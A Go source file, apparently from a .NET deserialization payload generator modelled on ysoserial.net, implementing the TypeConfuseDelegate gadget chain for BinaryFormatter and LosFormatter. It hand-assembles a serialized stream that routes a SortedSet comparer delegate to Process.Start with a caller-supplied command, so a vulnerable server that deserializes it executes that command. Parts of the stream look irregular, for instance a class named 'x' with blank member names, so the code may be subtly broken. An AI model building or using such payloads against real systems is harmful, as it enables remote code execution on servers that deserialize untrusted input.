package gadget

import (
	"g0serial/internal/model"
	"g0serial/internal/nrbf"
	"g0serial/internal/spec"
)

func init() { Register(&TypeConfuseDelegate{}) }

const (
	tcdFuncType  = "System.Func`3[[System.String],[System.String],[System.Diagnostics.Process,System,Version=4.0.0.0,Culture=neutral,PublicKeyToken=b77a5c561934e089]]"
	tcdSystemAsm = "System,Version=4.0.0.0,Culture=neutral,PublicKeyToken=b77a5c561934e089"
)

// sortedset raro
type TypeConfuseDelegate struct{}

func (*TypeConfuseDelegate) Name() string { return "TypeConfuseDelegate" }

func (*TypeConfuseDelegate) SupportedFormatters() []string {
	return []string{spec.FormatterBinaryFormatter, spec.FormatterLosFormatter}
}

func (g *TypeConfuseDelegate) Build(formatter string, cmd spec.Command, opts spec.Options) (model.Node, error) {
	return buildTCDStream(cmd.Arguments, cmd.FileName), nil
}

// con xaml
func BuildXAMLStream(xaml string) model.Bytes {
	return buildTCDStream(xaml, "")
}

func buildTCDStream(args, file string) model.Bytes {
	w := nrbf.NewRaw()

	w.Header()
	w.Library(2, "System")

	w.ClassWithMembersAndTypes(1,
		"System.Collections.Generic.SortedSet`1[[System.String,mscorlib]]",
		[]string{"Count", "Comparer", "Version", "Items"},
		[]byte{0, 1, 0, 1},
		[][]byte{{8}, nil, {8}, nil}, 2)
	w.Int32(2)
	w.Ref(3)
	w.Int32(0)
	w.Ref(4)

	w.SystemClassWithMembersAndTypes(3,
		"System.Collections.Generic.ComparisonComparer`1[[System.String]]",
		[]string{"_comparison"},
		[]byte{1}, [][]byte{nil})
	w.Ref(5)

	w.ArrayString(4, 2)
	w.String(6, args)
	w.String(7, file)

	w.SystemClassWithMembersAndTypes(5,
		"System.DelegateSerializationHolder",
		[]string{"Delegate", "", "x"},
		[]byte{1, 1, 1}, [][]byte{nil, nil, nil})
	w.Ref(8)
	w.NullMultiple256(0)
	w.NullMultiple256(0)

	w.SystemClassWithMembersAndTypes(8,
		"System.DelegateSerializationHolder+DelegateEntry",
		[]string{"type", "assembly", "", "targetTypeAssembly", "targetTypeName", "methodName", "delegateEntry"},
		[]byte{1, 1, 1, 1, 1, 1, 1},
		[][]byte{nil, nil, nil, nil, nil, nil, nil})
	w.String(11, tcdFuncType)
	w.String(12, "mscorlib")
	w.NullMultiple256(0)
	w.String(13, tcdSystemAsm)
	w.String(14, "System.Diagnostics.Process")
	w.String(15, "Start")
	w.Ref(16)

	w.SystemClassWithMembersAndTypes(9, "x",
		[]string{"", "", "", "", "", "", ""},
		[]byte{1, 1, 1, 1, 1, 0, 1},
		[][]byte{nil, nil, nil, nil, nil, {8}, nil})
	for i := 0; i < 5; i++ {
		w.NullMultiple256(0)
	}
	w.Int32(0)
	w.ClassWithID(10, 9)

	w.String(22, "Compare")
	w.NullMultiple256(0)
	w.String(24, "System.String")
	w.NullMultiple256(0)
	w.NullMultiple256(0)
	w.Int32(0)
	w.NullMultiple256(0)
	w.ClassWithID(16, 8)

	w.String(27, "System.Comparison`1[[System.String]]")
	w.Ref(12)
	w.NullMultiple256(0)
	w.Ref(12)
	w.Ref(24)
	w.Ref(22)

	return w.Bytes()
}
